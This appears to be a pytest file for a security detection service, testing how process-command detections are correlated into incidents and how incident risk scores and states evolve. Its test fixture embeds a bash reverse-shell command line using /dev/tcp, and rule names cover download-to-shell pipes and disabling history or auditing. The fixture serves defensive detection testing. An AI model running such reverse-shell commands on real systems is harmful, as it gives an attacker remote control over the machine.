"""SQLite verifies persistence; PostgreSQL locking is covered by integration tests."""

import hashlib
from datetime import UTC, datetime, timedelta
from uuid import uuid4

import pytest
from sqlalchemy import event as sqlalchemy_event
from sqlalchemy import func, select
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine
from sqlalchemy.orm.attributes import set_committed_value

from aegisx_api.correlation.defaults import create_default_correlation_engine
from aegisx_api.db.base import Base
from aegisx_api.incident.policies import registry
from aegisx_api.models.correlation import CorrelationCandidate
from aegisx_api.models.detection import Detection
from aegisx_api.models.device import Device
from aegisx_api.models.event import Event
from aegisx_api.models.incident import Incident, IncidentStatusTransition
from aegisx_api.services.behavior import behavior_candidates
from aegisx_api.services.correlation import CorrelationService
from aegisx_api.services.incident import IncidentService

TS = datetime(2026, 11, 14, 10, tzinfo=UTC)


@pytest.fixture
async def db():
    registry.clear()
    engine = create_async_engine("sqlite+aiosqlite:///:memory:")

    def sqlite_incident_utc(target, context, *unused):
        # SQLite drops tzinfo; model PostgreSQL timestamptz only in this fixture.
        if context.session.bind is not engine.sync_engine:
            return
        for name in ("first_evidence_at", "last_evidence_at"):
            value = target.__dict__.get(name)
            if value is not None and value.tzinfo is None:
                set_committed_value(target, name, value.replace(tzinfo=UTC))

    sqlalchemy_event.listen(Incident, "load", sqlite_incident_utc, restore_load_context=True)
    sqlalchemy_event.listen(Incident, "refresh", sqlite_incident_utc, restore_load_context=True)

    @sqlalchemy_event.listens_for(engine.sync_engine, "before_cursor_execute", retval=True)
    def sqlite_postgres_lock_stub(connection, cursor, statement, parameters, context, many):
        if statement.startswith(("SET LOCAL", "SELECT pg_advisory_xact_lock")):
            return "SELECT 1", ()
        return statement, parameters

    try:
        async with engine.begin() as connection:
            await connection.run_sync(Base.metadata.create_all)
        async with async_sessionmaker(engine, expire_on_commit=False)() as session:
            device = Device(
                id=uuid4(),
                external_id=f"behavior-test-{uuid4()}",
                name="Behavior fixture",
                os="Linux",
                os_version="test",
                kernel="test",
                architecture="x86_64",
                token_digest=hashlib.sha256(b"fixture").hexdigest(),
            )
            session.add(device)
            await session.flush()
            yield session, device
    finally:
        sqlalchemy_event.remove(Incident, "load", sqlite_incident_utc)
        sqlalchemy_event.remove(Incident, "refresh", sqlite_incident_utc)
        await engine.dispose()
        registry.clear()


async def evidence(session, device, *, rule="BASH_SOCKET_SHELL_V1", score=90, offset=0):
    ts = TS + timedelta(seconds=offset)
    source = Event(
        id=uuid4(),
        device_id=device.id,
        schema_version=1,
        timestamp=ts,
        event_type="process.command_line_observed",
        source="process_snapshot",
        severity_hint="normal",
        metadata_={},
        process_id=4321,
        executable="/usr/bin/bash",
        data={
            "pid": 4321,
            "ppid": 1,
            "name": "bash",
            "executable": "/usr/bin/bash",
            "command_line": ["bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/4321 0>&1"],
            "started_at": TS.isoformat(),
            "command_line_complete": True,
        },
    )
    det = Detection(
        id=uuid4(),
        device_id=device.id,
        source_event_id=source.id,
        source_event=source,
        rule_id=rule,
        timestamp=ts,
        severity="high",
        score_contribution=score,
        reason="Observed fixture pattern",
        evidence_event_ids=[str(source.id)],
    )
    session.add_all([source, det])
    await session.flush()
    return det


async def add_candidate(session, device, **kwargs):
    det = await evidence(session, device, **kwargs)
    candidate = behavior_candidates(device.id, [det])[0]
    session.add(candidate)
    await session.flush()
    return candidate


async def test_correlation_creates_command_candidate_without_listener_and_replay_is_idempotent(db):
    session, device = db
    det = await evidence(session, device)
    service = CorrelationService(create_default_correlation_engine())
    assert "STRONG_COMMAND_BEHAVIOR_V1" in service.strategy_ids_for([det])
    first = await service.correlate(session, device.id, [det], timedelta(minutes=5))
    assert len(first) == 1
    assert first[0].aggregate_score == 90
    assert first[0].events == [det.source_event]
    assert first[0].detections == [det]
    await session.flush()
    assert await service.correlate(session, device.id, [det], timedelta(minutes=5)) == ()
    assert await session.scalar(select(func.count()).select_from(CorrelationCandidate)) == 1


async def test_behavior_does_not_merge_different_source_events_or_devices(db):
    session, device = db
    download = await evidence(session, device, rule="DOWNLOAD_PIPE_SHELL_V1", score=75)
    history = await evidence(session, device, rule="SHELL_HISTORY_DISABLE_V1", score=35)
    assert behavior_candidates(device.id, [download, history]) == ()
    strong = await evidence(session, device)
    assert behavior_candidates(uuid4(), [strong]) == ()
    strong.source_event.data["command_line_complete"] = False
    assert behavior_candidates(device.id, [strong]) == ()


async def test_behavior_promotion_rejects_snapshot_argv_beyond_schema_bound(db):
    session, device = db
    det = await evidence(session, device)
    det.source_event.data["command_line"] = ["bash", *["x"] * 64]
    assert behavior_candidates(device.id, [det]) == ()


async def test_production_policy_creates_open_incident_and_repeats_do_not_inflate_risk(db):
    session, device = db
    service = IncidentService()
    first = await add_candidate(session, device)
    await service.process_candidate(session, first)
    await session.flush()
    incident = await session.scalar(select(Incident))
    assert incident is not None
    assert (incident.status, incident.disposition) == ("OPEN", "UNDETERMINED")
    assert incident.policy_id == "STRONG_COMMAND_POLICY"
    assert incident.risk_score == 90
    # Force a real round trip instead of depending on ORM identity-map retention.
    await session.refresh(incident, attribute_names=["first_evidence_at", "last_evidence_at"])
    assert incident.first_evidence_at == incident.last_evidence_at == TS
    await service.process_candidate(session, first)
    assert incident.version == 1
    repeat = await add_candidate(session, device, offset=5)
    await service.process_candidate(session, repeat)
    await session.flush()
    assert incident.risk_score == 90
    assert incident.version == 2
    corroboration = await add_candidate(
        session, device, rule="AUDIT_DISABLE_V1", score=85, offset=10
    )
    await service.process_candidate(session, corroboration)
    await session.flush()
    assert incident.risk_score == 100
    assert len(incident.candidates) == 3
    assert len(incident.detections) == 3
    assert await session.scalar(select(func.count()).select_from(IncidentStatusTransition)) == 1


async def test_frozen_incident_gets_no_new_evidence_and_new_candidate_creates_open_incident(db):
    session, device = db
    service = IncidentService()
    first = await add_candidate(session, device)
    await service.process_candidate(session, first)
    await session.flush()
    incident = await session.scalar(select(Incident))
    assert incident is not None
    incident.status = "RESOLVED"
    incident.disposition = "BENIGN"
    incident.closed_at = TS
    await session.flush()
    frozen_version = incident.version
    second = await add_candidate(session, device, offset=5)
    await service.process_candidate(session, second)
    await session.flush()
    await session.refresh(incident, attribute_names=["candidates"])
    assert len(incident.candidates) == 1
    assert incident.version == frozen_version
    incidents = (await session.scalars(select(Incident))).all()
    assert len(incidents) == 2
    new = next(item for item in incidents if item.id != incident.id)
    assert (new.status, new.disposition) == ("OPEN", "UNDETERMINED")
